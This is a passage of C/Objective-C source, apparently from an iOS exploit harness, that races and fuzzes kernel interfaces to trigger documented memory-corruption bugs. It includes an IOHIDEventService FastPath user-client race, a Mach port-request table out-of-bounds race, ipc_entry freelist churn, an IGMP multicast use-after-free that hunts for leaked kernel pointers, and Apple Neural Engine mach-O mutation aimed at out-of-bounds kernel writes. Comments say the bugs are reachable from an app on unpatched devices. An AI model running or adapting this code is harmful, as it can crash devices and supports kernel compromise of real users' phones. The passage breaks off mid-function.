            snprintf(tag, sizeof(tag), "hostinfo.fl%d", fl);
            uninit_scan(buf, (size_t)cnt * 4, tag);
        }
    }
    // task_info flavors (TASK_BASIC_INFO_64=5 etc, sweep wide)
    for (int fl = 1; fl <= 40; fl++) {
        memset(buf, 0xCC, sizeof(buf));
        mach_msg_type_number_t cnt = 2048;
        kern_return_t kr = task_info(self, (task_flavor_t)fl,
                                     (task_info_t)buf, &cnt);
        if (kr == KERN_SUCCESS && cnt > 0) {
            snprintf(tag, sizeof(tag), "taskinfo.fl%d", fl);
            uninit_scan(buf, (size_t)cnt * 4, tag);
        }
    }
    // sysctl sweep: kern.* numeric leaves often carry uninit padding
    {
        static const char *names[] = {
            "kern.ipc", "kern.maxvnodes", "kern.maxproc", "kern.argmax",
            "kern.hostuuid", "kern.uuid", "kern.boottime", "kern.osversion",
            "kern.osproductversion", "kern.version", "kern.hostname",
            "net.inet.ip.forwarding", "net.inet6.ip6.forwarding",
            "hw.machine", "hw.model", "hw.target", "hw.targetvariant",
            "kern.monotonic", "kern.walltime", NULL
        };
        for (int i = 0; names[i]; i++) {
            memset(buf, 0xCC, sizeof(buf));
            size_t sz = sizeof(buf);
            if (sysctlbyname(names[i], buf, &sz, NULL, 0) == 0 && sz > 8) {
                snprintf(tag, sizeof(tag), "sysctl.%s", names[i]);
                uninit_scan(buf, sz, tag);
            }
        }
    }
    sum_line("uninit: sweep done hits=%d", uninit_hits);
    log_line("[i] uninit: done hits=%d\n", uninit_hits);
}

// ===== CVE-2026-28992: IOHIDEventServiceFastPathUserClient lifecycle race =====
// sel2 copyEvent bypasses the per-userclient command gate entirely; sel1
// close / sel0 open run gated but mutate shared provider client state
// outside the per-connection IOLock that sel2 holds. Ported from
// 0xjohnnydev UAFPoc ViewController (Johnny Franks, iOS 18.7.x A12/A17).
// May panic - placed before ipopt.
static const char kHidfpGateXML[] =
    "<dict>"
    "<key>FastPathHasEntitlement</key><true/>"
    "<key>FastPathMotionEventEntitlement</key><true/>"
    "</dict>";

static kern_return_t hidfp_gate(io_connect_t c)
{
    uint64_t scalar = 0;
    return IOConnectCallMethod(c, 0, &scalar, 1,
        kHidfpGateXML, sizeof(kHidfpGateXML), NULL, NULL, NULL, NULL);
}

static volatile int hidfp_stop;
static volatile unsigned long hidfp_rd_iters, hidfp_life_cycles,
    hidfp_churn_iters, hidfp_term_iters, hidfp_anomalies;

static void *hidfp_reader(void *arg)
{
    io_connect_t c = (io_connect_t)(uintptr_t)arg;
    uint64_t in[2] = { 0, 1 };
    uint8_t out[256];
    while (!hidfp_stop) {
        size_t osz = sizeof(out);
        memset(out, 0, sizeof(out));
        kern_return_t kr = IOConnectCallMethod(c, 2, in, 2,
            NULL, 0, NULL, NULL, out, &osz);
        hidfp_rd_iters++;
        if (kr != KERN_SUCCESS && kr != 0xE00002CD && kr != 0xE00002BC
            && kr != 0xE00002BE && kr != 0xE00002C2 && kr != 0xE00002C5
            && (kr & 0xFFFF0000) != 0x10000000) {
            hidfp_anomalies++;
        }
        if ((hidfp_rd_iters & 0x3F) == 0) sched_yield();
    }
    return NULL;
}

static void *hidfp_lifecycle(void *arg)
{
    io_connect_t c = (io_connect_t)(uintptr_t)arg;
    uint64_t s = 0;
    while (!hidfp_stop) {
        IOConnectCallMethod(c, 1, &s, 1, NULL, 0, NULL, NULL, NULL, NULL);
        hidfp_gate(c);
        hidfp_life_cycles++;
    }
    return NULL;
}

static void *hidfp_churn(void *arg)
{
    io_connect_t c = (io_connect_t)(uintptr_t)arg;
    uint64_t s = 0;
    while (!hidfp_stop) {
        IOConnectCallMethod(c, 1, &s, 1, NULL, 0, NULL, NULL, NULL, NULL);
        hidfp_gate(c);
        hidfp_churn_iters++;
        if ((hidfp_churn_iters & 0x1F) == 0) sched_yield();
    }
    return NULL;
}

static void *hidfp_termrace(void *arg)
{
    io_service_t svc = (io_service_t)(uintptr_t)arg;
    while (!hidfp_stop) {
        io_connect_t c = MACH_PORT_NULL;
        if (IOServiceOpen(svc, mach_task_self(), 2, &c) == KERN_SUCCESS
            && c != MACH_PORT_NULL) {
            if (hidfp_gate(c) == KERN_SUCCESS) {
                mach_port_destroy(mach_task_self(), c);
                hidfp_term_iters++;
            } else {
                IOServiceClose(c);
            }
        }
    }
    return NULL;
}

static void hidfp_uaf_probe(void)
{
    log_line("[i] hidfp: CVE-2026-28992 FastPath lifecycle race start\n");
    io_iterator_t it = IO_OBJECT_NULL;
    if (IOServiceGetMatchingServices(kIOMainPortDefault,
            IOServiceMatching("IOHIDEventService"), &it) != KERN_SUCCESS) {
        sum_line("hidfp: no IOHIDEventService iter");
        return;
    }

    io_connect_t conns[12];
    io_service_t provider = MACH_PORT_NULL;
    int nconn = 0;
    io_object_t e;
    while ((e = IOIteratorNext(it)) != IO_OBJECT_NULL && nconn == 0) {
        io_connect_t c0 = MACH_PORT_NULL;
        if (IOServiceOpen(e, mach_task_self(), 2, &c0) != KERN_SUCCESS
            || c0 == MACH_PORT_NULL) {
            IOObjectRelease(e);
            continue;
        }
        if (hidfp_gate(c0) != KERN_SUCCESS) {
            IOServiceClose(c0);
            IOObjectRelease(e);
            continue;
        }
        // found a gateable provider; open remaining conns on same service
        provider = e; /* keep ref: do NOT release */
        conns[0] = c0;
        nconn = 1;
        for (int i = 1; i < 12; i++) {
            io_connect_t c = MACH_PORT_NULL;
            if (IOServiceOpen(e, mach_task_self(), 2, &c) == KERN_SUCCESS
                && c != MACH_PORT_NULL && hidfp_gate(c) == KERN_SUCCESS) {
                conns[nconn++] = c;
            } else if (c != MACH_PORT_NULL) {
                IOServiceClose(c);
            }
        }
        char en[128] = "?";
        IORegistryEntryGetName(e, en);
        sum_line("hidfp: provider=%s conns=%d", en, nconn);
        if (nconn < 4) {
            // not enough - release and keep scanning
            for (int i = 0; i < nconn; i++) IOServiceClose(conns[i]);
            IOObjectRelease(provider);
            provider = MACH_PORT_NULL;
            nconn = 0;
        }
    }
    IOObjectRelease(it);

    if (nconn < 4 || provider == MACH_PORT_NULL) {
        sum_line("hidfp: only %d gated conns - abort", nconn);
        log_line("[i] hidfp: insufficient conns, done\n");
        return;
    }

    hidfp_stop = 0;
    hidfp_rd_iters = hidfp_life_cycles = hidfp_churn_iters = 0;
    hidfp_term_iters = hidfp_anomalies = 0;

    pthread_t th[16];
    int nth = 0;
    // readers on conn[1..4], lifecycle on conn[0], churn on conn[5..11],
    // termination storm on provider
    for (int i = 1; i < nconn && i <= 4; i++)
        pthread_create(&th[nth++], NULL, hidfp_reader,
                       (void *)(uintptr_t)conns[i]);
    pthread_create(&th[nth++], NULL, hidfp_lifecycle,
                   (void *)(uintptr_t)conns[0]);
    for (int i = 5; i < nconn; i++)
        pthread_create(&th[nth++], NULL, hidfp_churn,
                       (void *)(uintptr_t)conns[i]);
    pthread_create(&th[nth++], NULL, hidfp_termrace,
                   (void *)(uintptr_t)provider);

    // ~30s stress window; log progress every 5s
    for (int t = 0; t < 6 && !hidfp_stop; t++) {
        sleep(5);
        sum_line("hidfp: t=%ds rd=%lu life=%lu churn=%lu term=%lu anom=%lu",
                 (t + 1) * 5, hidfp_rd_iters, hidfp_life_cycles,
                 hidfp_churn_iters, hidfp_term_iters, hidfp_anomalies);
    }
    hidfp_stop = 1;
    for (int i = 0; i < nth; i++) pthread_join(th[i], NULL);

    for (int i = 0; i < nconn; i++) {
        uint64_t s = 0;
        IOConnectCallMethod(conns[i], 1, &s, 1, NULL, 0, NULL, NULL, NULL, NULL);
        IOServiceClose(conns[i]);
    }
    IOObjectRelease(provider);
    sum_line("hidfp: done rd=%lu life=%lu churn=%lu term=%lu anom=%lu",
             hidfp_rd_iters, hidfp_life_cycles, hidfp_churn_iters,
             hidfp_term_iters, hidfp_anomalies);
    log_line("[i] hidfp: done\n");
}

// ===== ipc port-request table race (duper-cves 09_kernel_uaf §1) =====
// iOS 27.2 added bounds+NULL traps to every index-consumer of the per-space
// port-request table (ipc_port.c: dead-name/send-possible notification
// records, 16-byte stride). 27.0/18.x has unchecked idx*16 loads and
// conditional OOB writes through a stale saved index. App-reachable via
// mach_port_request_notification + port teardown + mach_msg send race.
// May panic.
#define IPCTAB_NPORTS 192
static volatile int ipctab_stop;
static volatile unsigned long ipctab_regs, ipctab_dallocs, ipctab_sends;

typedef struct {
    mach_port_t ports[IPCTAB_NPORTS];
    mach_port_t notify;
} ipctab_ctx_t;

static void *ipctab_reg(void *arg)
{
    ipctab_ctx_t *cx = (ipctab_ctx_t *)arg;
    mach_msg_type_name_t prev = 0;
    while (!ipctab_stop) {
        for (int i = 0; i < IPCTAB_NPORTS; i++) {
            kern_return_t kr = mach_port_request_notification(
                mach_task_self(), cx->ports[i], MACH_NOTIFY_DEAD_NAME, 0,
                cx->notify, MACH_MSG_TYPE_MAKE_SEND_ONCE, &prev);
            if (kr == KERN_SUCCESS) ipctab_regs++;
            kr = mach_port_request_notification(
                mach_task_self(), cx->ports[i], MACH_NOTIFY_SEND_POSSIBLE, 0,
                cx->notify, MACH_MSG_TYPE_MAKE_SEND_ONCE, &prev);
            if (kr == KERN_SUCCESS) ipctab_regs++;
        }
        sched_yield();
    }
    return NULL;
}

static void *ipctab_teardown(void *arg)
{
    ipctab_ctx_t *cx = (ipctab_ctx_t *)arg;
    while (!ipctab_stop) {
        for (int i = 0; i < IPCTAB_NPORTS; i++) {
            // drop send rights + destroy name -> request-table entry teardown
            mach_port_mod_refs(mach_task_self(), cx->ports[i],
                               MACH_PORT_RIGHT_SEND, -8);
            mach_port_deallocate(mach_task_self(), cx->ports[i]);
            mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE,
                               &cx->ports[i]);
            mach_port_insert_right(mach_task_self(), cx->ports[i],
                cx->ports[i], MACH_MSG_TYPE_MAKE_SEND);
            ipctab_dallocs++;
        }
        sched_yield();
    }
    return NULL;
}

static void *ipctab_send(void *arg)
{
    ipctab_ctx_t *cx = (ipctab_ctx_t *)arg;
    struct {
        mach_msg_header_t hdr;
        char body[64];
    } msg;
    memset(&msg, 0, sizeof(msg));
    msg.hdr.msgh_size = sizeof(msg);
    msg.hdr.msgh_remote_port = cx->ports[0];
    msg.hdr.msgh_local_port = MACH_PORT_NULL;
    msg.hdr.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND,
                                       MACH_MSG_TYPE_MAKE_SEND_ONCE);
    msg.hdr.msgh_id = 0x1337;
    while (!ipctab_stop) {
        for (int i = 0; i < IPCTAB_NPORTS; i++) {
            msg.hdr.msgh_remote_port = cx->ports[i];
            kern_return_t kr = mach_msg(&msg.hdr, MACH_SEND_MSG,
                                        sizeof(msg), 0, MACH_PORT_NULL,
                                        MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
            (void)kr;
            ipctab_sends++;
        }
    }
    return NULL;
}

static void ipctab_probe(void)
{
    log_line("[i] ipctab: port-request table OOB race start\n");
    ipctab_ctx_t *cx = calloc(1, sizeof(ipctab_ctx_t));
    if (!cx) return;
    for (int i = 0; i < IPCTAB_NPORTS; i++) {
        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE,
                               &cx->ports[i]) != KERN_SUCCESS) {
            sum_line("ipctab: port alloc fail at %d", i);
            free(cx);
            return;
        }
        mach_port_insert_right(mach_task_self(), cx->ports[i],
            cx->ports[i], MACH_MSG_TYPE_MAKE_SEND);
    }
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE,
                           &cx->notify) != KERN_SUCCESS) {
        sum_line("ipctab: notify alloc fail");
        free(cx);
        return;
    }
    mach_port_insert_right(mach_task_self(), cx->notify,
        cx->notify, MACH_MSG_TYPE_MAKE_SEND);

    ipctab_stop = 0;
    ipctab_regs = ipctab_dallocs = ipctab_sends = 0;
    pthread_t t1, t2, t3;
    pthread_create(&t1, NULL, ipctab_reg, cx);
    pthread_create(&t2, NULL, ipctab_teardown, cx);
    pthread_create(&t3, NULL, ipctab_send, cx);
    for (int t = 0; t < 6 && !ipctab_stop; t++) {
        sleep(5);
        sum_line("ipctab: t=%ds regs=%lu dallocs=%lu sends=%lu",
                 (t + 1) * 5, ipctab_regs, ipctab_dallocs, ipctab_sends);
    }
    ipctab_stop = 1;
    pthread_join(t1, NULL); pthread_join(t2, NULL); pthread_join(t3, NULL);

    for (int i = 0; i < IPCTAB_NPORTS; i++) {
        mach_port_mod_refs(mach_task_self(), cx->ports[i],
                           MACH_PORT_RIGHT_RECEIVE, -1);
        mach_port_mod_refs(mach_task_self(), cx->ports[i],
                           MACH_PORT_RIGHT_SEND, -1);
    }
    mach_port_mod_refs(mach_task_self(), cx->notify,
                       MACH_PORT_RIGHT_RECEIVE, -1);
    mach_port_mod_refs(mach_task_self(), cx->notify,
                       MACH_PORT_RIGHT_SEND, -1);
    free(cx);
    sum_line("ipctab: done regs=%lu dallocs=%lu sends=%lu",
             ipctab_regs, ipctab_dallocs, ipctab_sends);
    log_line("[i] ipctab: done\n");
}

// ===== ipc_entry/ipc_misc freelist churn (112517/112516/112514 family) =====
// 27.2 added NULL-guards on ipc_entry/ipc_misc freelist pops; pre-fix the
// freelist unlink can hand out a half-torn entry -> UAF/type confusion.
// Pure mach_port alloc/destroy/insert/extract storm across threads.
// May panic.
static volatile int ipcf_stop;
static volatile unsigned long ipcf_ops;

static void *ipcf_worker(void *arg)
{
    long id = (long)arg;
    mach_port_t p;
    unsigned long local = 0;
    while (!ipcf_stop) {
        if (mach_port_allocate(mach_task_self(),
                MACH_PORT_RIGHT_RECEIVE, &p) == KERN_SUCCESS) {
            local++;
            mach_port_insert_right(mach_task_self(), p, p,
                                   MACH_MSG_TYPE_MAKE_SEND);
            local++;
            // destroy receive while send refs float = freelist churn
            mach_port_mod_refs(mach_task_self(), p,
                               MACH_PORT_RIGHT_RECEIVE, -1);
            local++;
            mach_port_mod_refs(mach_task_self(), p,
                               MACH_PORT_RIGHT_SEND, -1);
            local++;
        }
        if ((local & 0x3FF) == 0) {
            __sync_fetch_and_add(&ipcf_ops, local);
            local = 0;
        }
    }
    __sync_fetch_and_add(&ipcf_ops, local);
    return NULL;
}

static void ipcfree_probe(void)
{
    log_line("[i] ipcf: ipc_entry freelist churn start\n");
    ipcf_stop = 0;
    ipcf_ops = 0;
    pthread_t th[12];
    int nth = 0;
    for (long i = 0; i < 12; i++)
        pthread_create(&th[nth++], NULL, ipcf_worker, (void *)i);
    for (int t = 0; t < 6 && !ipcf_stop; t++) {
        sleep(5);
        sum_line("ipcf: t=%ds ops=%lu", (t + 1) * 5, ipcf_ops);
    }
    ipcf_stop = 1;
    for (int i = 0; i < nth; i++) pthread_join(th[i], NULL);
    sum_line("ipcf: done ops=%lu - PANIC=hit", ipcf_ops);
    log_line("[i] ipcf: done\n");
}

// ===== CVE-2026-86916: IGMP/multicast ip_msource UAF =====
// Kernel UAF fixed ONLY in iOS 26.7/27 + macOS - never backported to
// 18.x, so live on 18.7.8. ip_msource RB-tree nodes (kalloc.48) freed
// while membership/filter state still references them; getsourcefilter /
// IP_MSFILTER walks read stale nodes, drop/leave races give UAF write
// via RB rotation. App-reachable via plain multicast setsockopts.
// Research: HiItsMe2117 ios26-kernel-research. May panic.
// iOS SDK lacks group_filter/MCAST_MSFILTER - define BSD layout manually
#ifndef MCAST_MSFILTER
#define MCAST_MSFILTER 74
#endif
#ifndef MCAST_INCLUDE
#define MCAST_INCLUDE 0
#define MCAST_EXCLUDE 1
#endif
#ifndef HAVE_GROUP_FILTER
struct av_group_filter {
    uint32_t gf_interface;
    struct sockaddr_storage gf_group;
    uint32_t gf_fmode;
    uint32_t gf_numsrc;
    struct sockaddr_storage gf_slist[1];
};
#define group_filter av_group_filter
#endif

#define IGMAP_NSOCK 24
#define IGMAP_NSRC 32
static volatile int igmp_stop;
static volatile unsigned long igmp_ops, igmp_reads, igmp_kptrs;

typedef struct {
    int fd;
    struct in_addr grp;
    struct in_addr srcs[IGMAP_NSRC];
} igmp_ctx_t;

static void *igmp_churn(void *arg)
{
    igmp_ctx_t *cx = (igmp_ctx_t *)arg;
    struct ip_mreq m;
    struct ip_mreq_source ms;
    int i = 0;
    while (!igmp_stop) {
        i++;
        // join/leave group
        m.imr_multiaddr = cx->grp;
        m.imr_interface.s_addr = htonl(INADDR_ANY);
        setsockopt(cx->fd, IPPROTO_IP, IP_ADD_MEMBERSHIP, &m, sizeof(m));
        igmp_ops++;
        // add/drop source filters round-robin
        ms.imr_multiaddr = cx->grp;
        ms.imr_interface.s_addr = htonl(INADDR_ANY);
        ms.imr_sourceaddr = cx->srcs[i % IGMAP_NSRC];
        setsockopt(cx->fd, IPPROTO_IP, IP_ADD_SOURCE_MEMBERSHIP,
                   &ms, sizeof(ms));
        igmp_ops++;
        ms.imr_sourceaddr = cx->srcs[(i + 7) % IGMAP_NSRC];
        setsockopt(cx->fd, IPPROTO_IP, IP_DROP_SOURCE_MEMBERSHIP,
                   &ms, sizeof(ms));
        igmp_ops++;
        // read the source-filter tree (UAF read path)
        uint8_t rbuf[2048];
        socklen_t rl = sizeof(rbuf);
        memset(rbuf, 0, sizeof(rbuf));
        struct group_filter gf;
        gf.gf_interface = 0;
        gf.gf_group = (struct sockaddr_storage){0};
        gf.gf_group.ss_family = AF_INET;
        memcpy(&((struct sockaddr_in *)&gf.gf_group)->sin_addr,
               &cx->grp, 4);
        gf.gf_fmode = MCAST_INCLUDE;
        gf.gf_numsrc = 0;
        getsockopt(cx->fd, IPPROTO_IP, MCAST_MSFILTER, &gf, &rl);
        igmp_reads++;
        // periodic leave
        if ((i & 7) == 0)
            setsockopt(cx->fd, IPPROTO_IP, IP_DROP_MEMBERSHIP,
                       &m, sizeof(m));
        sched_yield();
    }
    return NULL;
}

static void *igmp_reader(void *arg)
{
    igmp_ctx_t *cx = (igmp_ctx_t *)arg;
    // getsourcefilter-style bulk read via IP_MSFILTER with big slist
    while (!igmp_stop) {
        struct group_filter gf;
        memset(&gf, 0, sizeof(gf));
        gf.gf_interface = 1; /* lo0-ish; kernel tolerates */
        gf.gf_group.ss_family = AF_INET;
        memcpy(&((struct sockaddr_in *)&gf.gf_group)->sin_addr,
               &cx->grp, 4);
        gf.gf_fmode = MCAST_INCLUDE;
        gf.gf_numsrc = IGMAP_NSRC;
        socklen_t rl = sizeof(gf) + IGMAP_NSRC * sizeof(struct sockaddr_storage);
        uint8_t *buf = calloc(1, rl);
        memcpy(buf, &gf, sizeof(gf));
        int gr = getsockopt(cx->fd, IPPROTO_IP, MCAST_MSFILTER, buf, &rl);
        // scan response for kernel pointers = reclaimed/stale node data
        if (gr == 0) {
            uint64_t *q = (uint64_t *)buf;
            for (socklen_t k = 0; k + 8 <= rl; k += 8) {
                uint64_t v = q[k / 8];
                if ((v >> 40) == 0xFFFFFF || (v >> 44) == 0xFFFFF) {
                    igmp_kptrs++;
                    if (igmp_kptrs <= 8)
                        log_line("[!] igmp: kptr %#llx in msfilter resp\n",
                                 (unsigned long long)v);
                    break;
                }
            }
        }
        free(buf);
        igmp_reads++;
        usleep(2000);
    }
    return NULL;
}

static void igmp_uaf_probe(void)
{
    log_line("[i] igmp: CVE-2026-86916 multicast UAF start\n");
    igmp_ctx_t ctxs[IGMAP_NSOCK];
    memset(ctxs, 0, sizeof(ctxs));
    int n = 0;
    for (int i = 0; i < IGMAP_NSOCK; i++) {
        int fd = socket(AF_INET, SOCK_DGRAM, 0);
        if (fd < 0) break;
        ctxs[i].fd = fd;
        ctxs[i].grp.s_addr = htonl(0xE0000001u + i); /* 224.0.0.x */
        for (int j = 0; j < IGMAP_NSRC; j++)
            ctxs[i].srcs[j].s_addr = htonl(0x0A000001u + j);
        n++;
    }
    if (!n) { sum_line("igmp: no sockets"); return; }

    igmp_stop = 0;
    igmp_ops = igmp_reads = igmp_kptrs = 0;
    pthread_t th[IGMAP_NSOCK + 8];
    int nth = 0;
    for (int i = 0; i < n; i++)
        pthread_create(&th[nth++], NULL, igmp_churn, &ctxs[i]);
    for (int i = 0; i < n && i < 8; i++)
        pthread_create(&th[nth++], NULL, igmp_reader, &ctxs[i]);

    for (int t = 0; t < 6 && !igmp_stop; t++) {
        sleep(5);
        sum_line("igmp: t=%ds ops=%lu reads=%lu kptrs=%lu",
                 (t + 1) * 5, igmp_ops, igmp_reads, igmp_kptrs);
    }
    igmp_stop = 1;
    for (int i = 0; i < nth; i++) pthread_join(th[i], NULL);
    for (int i = 0; i < n; i++) close(ctxs[i].fd);
    sum_line("igmp: done ops=%lu reads=%lu kptrs=%lu - PANIC=hit",
             igmp_ops, igmp_reads, igmp_kptrs);
    log_line("[i] igmp: done\n");
}

// ===== CVE-2026-84494/112696: ANE program symbolIndex OOB =====
// AppleH16ANEInterface kernel parser trusts program symbolIndex -> OOB
// into kernel tables with storeback ("write kernel memory"). Reach:
// _ANEClient loadModel -> programLoadFromMachoFile, app-reachable, no
// entitlement (duper-cves 11_kext_oob PROVEN). We ship a known-good ANE
// mach-O (weightBufs model_tmp.hwx) and fuzz index-bearing fields.
static void ane_hwx_probe(void)
{
    log_line("[i] anehwx: ANE mach-O symbolIndex OOB start\n");
    static void *ane_fw;
    if (!ane_fw)
        ane_fw = dlopen("/System/Library/PrivateFrameworks/"
                        "AppleNeuralEngine.framework/AppleNeuralEngine",
                        RTLD_NOW);
    if (!ane_fw) { sum_line("anehwx: fw dlopen fail"); return; }
    Class ANEClient = NSClassFromString(@"_ANEClient");
    Class ANEModel  = NSClassFromString(@"_ANEModel");
    if (!ANEClient || !ANEModel) { sum_line("anehwx: classes missing"); return; }

    // stage mach-O into tmp
    NSString *tmp = [NSTemporaryDirectory() stringByAppendingPathComponent:
                     @"ane_hwx.macho"];
    NSString *res = [[NSBundle mainBundle] pathForResource:@"ane_hwx"
                                                     ofType:@"bin"];
    if (!res) { sum_line("anehwx: resource missing"); return; }
    NSData *orig = [NSData dataWithContentsOfFile:res];
    if (!orig || orig.length < 0x1000) { sum_line("anehwx: bad blob"); return; }
    [orig writeToFile:tmp atomically:YES];
    log_line("[i] anehwx: staged %lu bytes -> %@\n",
             (unsigned long)orig.length, tmp);

    id anec = [ANEClient performSelector:@selector(sharedConnection)];
    if (!anec) { sum_line("anehwx: no sharedConnection"); return; }

    // baseline load
    NSURL *url = [NSURL fileURLWithPath:tmp];
    id md = [ANEModel performSelector:@selector(modelAtURL:key:)
                           withObject:url withObject:@""];
    if (!md) { sum_line("anehwx: modelAtURL nil"); return; }
    NSMutableDictionary *opts = [NSMutableDictionary dictionary];
    [opts setValue:tmp forKey:@"kANEFIsInMemoryModelTypeKey"];
    NSError *err = nil;
    BOOL ok = ((BOOL (*)(id,SEL,id,id,unsigned,NSError**))
               objc_msgSend)(anec,
                   @selector(loadModel:options:qos:error:),
                   md, opts, 2, &err);
    unsigned long long ph = [[md valueForKey:@"programHandle"]
                             unsignedLongLongValue];
    sum_line("anehwx: baseline load ok=%d handle=%#llx err=%@",
             ok, ph, err.localizedDescription);
    if (!ph) { log_line("[i] anehwx: baseline failed, skip fuzz\n"); return; }

    // mutation sweep: parse mach-o load commands, target LC_SYMTAB and
    // custom ANE cmd payloads (cmd=0x4) where symbolIndex lives.
    NSMutableData *work = [orig mutableCopy];
    uint8_t *b = work.mutableBytes;
    NSUInteger len = work.length;
    int tried = 0, loaded = 0;

    // collect hot ranges: symtab + custom cmds
    struct { NSUInteger off, size; } hot[64];
    int nhot = 0;
    {
        struct mach_header_64 *mh = (void *)b;
        uint8_t *lc = b + sizeof(*mh);
        for (uint32_t i = 0; i < mh->ncmds && i < 64 && nhot < 60; i++) {
            struct load_command *c = (void *)lc;
            if (c->cmdsize < 8 || lc + c->cmdsize > b + len) break;
            if (c->cmd == LC_SYMTAB) {
                struct symtab_command *sc = (void *)lc;
                hot[nhot].off = sc->symoff;
                hot[nhot].size = sc->nsyms * 16;
                nhot++;
                hot[nhot].off = sc->stroff;
                hot[nhot].size = sc->strsize;
                nhot++;
            } else if (c->cmd == 0x4 && c->cmdsize > 64) {
                // custom ANE program command - payload after 8B header
                hot[nhot].off = (lc - b) + 8;
                hot[nhot].size = c->cmdsize - 8;
                nhot++;
            }
            lc += c->cmdsize;
        }
    }
    sum_line("anehwx: %d hot ranges", nhot);

    static const uint32_t muts[] = { 0x7FFFFFFF, 0x80000000,
                                     0xFFFFFFFE, 0x10000, 0xFFFF };
    for (int r = 0; r < nhot && tried < 600; r++) {
        for (NSUInteger off = hot[r].off;
             off + 4 <= hot[r].off + hot[r].size && tried < 600;
             off += 4) {
            uint32_t v;
            memcpy(&v, b + off, 4);
            // only mutate plausible small index/count fields
            if (v == 0 || v > 0x100000) continue;
            uint32_t orig_v = v;
            for (int m = 0; m < 5 && tried < 600; m++) {
                memcpy(b + off, &muts[m], 4);
                [work writeToFile:tmp atomically:YES];
                @autoreleasepool {
                    NSURL *u2 = [NSURL fileURLWithPath:tmp];
                    id md2 = [ANEModel performSelector:@selector(modelAtURL:key:)
                                           withObject:u2 withObject:@""];
                    if (!md2) continue;
                    NSMutableDictionary *o2 = [NSMutableDictionary dictionary];
                    [o2 setValue:tmp forKey:@"kANEFIsInMemoryModelTypeKey"];
                    NSError *e2 = nil;
                    ((BOOL (*)(id,SEL,id,id,unsigned,NSError**))
                     objc_msgSend)(anec,
                         @selector(loadModel:options:qos:error:),
                         md2, o2, 1, &e2);
                    unsigned long long h2 =
                        [[md2 valueForKey:@"programHandle"] unsignedLongLongValue];
                    if (h2) loaded++;
                    tried++;
                }
            }
            memcpy(b + off, &orig_v, 4);
        }
    }
    // fallback: generic u16 sweep over whole file tail
    for (NSUInteger off = 0x4000; off + 2 <= len && tried < 900; off += 2) {
        uint16_t v;
        memcpy(&v, b + off, 2);
        if (v == 0 || v > 0x4000) continue;
        uint16_t ov = v;
        uint16_t mv = 0xFFFF;
        memcpy(b + off, &mv, 2);
        [work writeToFile:tmp atomically:YES];
        @autoreleasepool {
            NSURL *u2 = [NSURL fileURLWithPath:tmp];
            id md2 = [ANEModel performSelector:@selector(modelAtURL:key:)
                               withObject:u2 withObject:@""];
            if (md2) {
                NSMutableDictionary *o2 = [NSMutableDictionary dictionary];
                [o2 setValue:tmp forKey:@"kANEFIsInMemoryModelTypeKey"];
                NSError *e2 = nil;
                ((BOOL (*)(id,SEL,id,id,unsigned,NSError**))
                 objc_msgSend)(anec,
                     @selector(loadModel:options:qos:error:),
                     md2, o2, 1, &e2);
                tried++;
            }
        }
        memcpy(b + off, &ov, 2);
    }
    sum_line("anehwx: fuzz done tried=%d loaded=%d - PANIC=hit", tried, loaded);
    log_line("[i] anehwx: done\n");
}

// ===== CVE-2026-84494/112696: ANE SendRequest symbolIndex OOB =====
// processInputBufferMappingInfo/OutputBufferMappingInfo trust
// inputBufferSymbolIndex[] from H11ANEProgramRequestArgsStruct -> OOB
// read x16 / write x0x200 into kernel tables (duper-cves PROVEN).
// Direct path: H11ANEIn user client sel0 DeviceOpen + sel2
// ProgramSendRequest (ANEDirectIn from weightBufs exploit).
struct ANEDevInfo { uint64_t f[11]; };
struct ANEReqArgs {
    uint64_t programHandle;      // 0x00
    uint64_t field_8;            // 0x08
    uint32_t procedureId;        // 0x10
    uint32_t field_14;
    uint64_t field_18;
    uint64_t field_20;
    uint32_t total_InputBuffers; // 0x28
    char     inputBufferSymbolIndex[256];   // 0x2c
    uint32_t inputBufferSurfaceId[255];     // 0x12c
    uint32_t total_OutputBuffers;           // 0x528
    char     OutputBuffers[256];            // 0x52c
    uint32_t outputBufferSurfaceId[255];    // 0x62c
    uint32_t total_IntermediateBuffers;     // 0xa28
    uint32_t IntermediateBufferSurfaceId[3];
    uint64_t callBack;
    uint64_t refCon;
    char     field_A48[4];
    uint32_t weightsBufferSurfaceId;
    uint64_t EventsAddr;
    uint64_t field_A58;
};
static IOSurfaceRef ane_mk_surface(uint32_t w, uint32_t h)
{
    NSDictionary *p = @{
        (id)kIOSurfaceWidth: @(w), (id)kIOSurfaceHeight: @(h),
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @0x42475241,
    };
    return IOSurfaceCreate((__bridge CFDictionaryRef)p);
}
static void ane_req_probe(void)
{
    log_line("[i] anereq: ANE SendRequest symbolIndex OOB start\n");
    static void *ane_fw;
    if (!ane_fw)
        ane_fw = dlopen("/System/Library/PrivateFrameworks/"
                        "AppleNeuralEngine.framework/AppleNeuralEngine",
                        RTLD_NOW);
    if (!ane_fw) { sum_line("anereq: fw dlopen fail"); return; }
    Class ANEClient = NSClassFromString(@"_ANEClient");
    Class ANEModel  = NSClassFromString(@"_ANEModel");
    if (!ANEClient || !ANEModel) { sum_line("anereq: classes missing"); return; }

    // load MIL model via correct sequence: modelAtURLWithSourceURL +
    // compileModel + doLoadModel (CVE-2026-43748 PoC order). programHandle
    // comes from doLoadModel; modelAtURL:key:/loadModel: alone gave ph=0.
    NSString *model_dir = [[NSBundle mainBundle] pathForResource:@"model"
                                                            ofType:nil];
    if (!model_dir) { sum_line("anereq: model dir missing"); return; }
    NSURL *url = [NSURL fileURLWithPath:model_dir isDirectory:YES];
    NSString *key = @"XVRC27/mach_msg_min/model.anehash";
    NSDictionary *opts = @{
        @"kANEFModelCacheIdentifierUsingSourceURLKey": @YES,
        @"kANEFCompilationInitiatedByE5MLKey": @YES,
        @"kANEFCompilerOptionsFilenameKey": @"options.plist",
        @"kANEFModelType": @"kANEFModelMIL",
        @"kANEFNetPlistFilenameKey": @"model.mil",
    };
    id anec = [ANEClient performSelector:@selector(sharedConnection)];
    if (!anec) { sum_line("anereq: no sharedConnection"); return; }
    id md = ((id (*)(id,SEL,id,id,id,id))objc_msgSend)(
        ANEModel, @selector(modelAtURLWithSourceURL:sourceURL:key:cacheURLIdentifier:),
        url, url, key, nil);
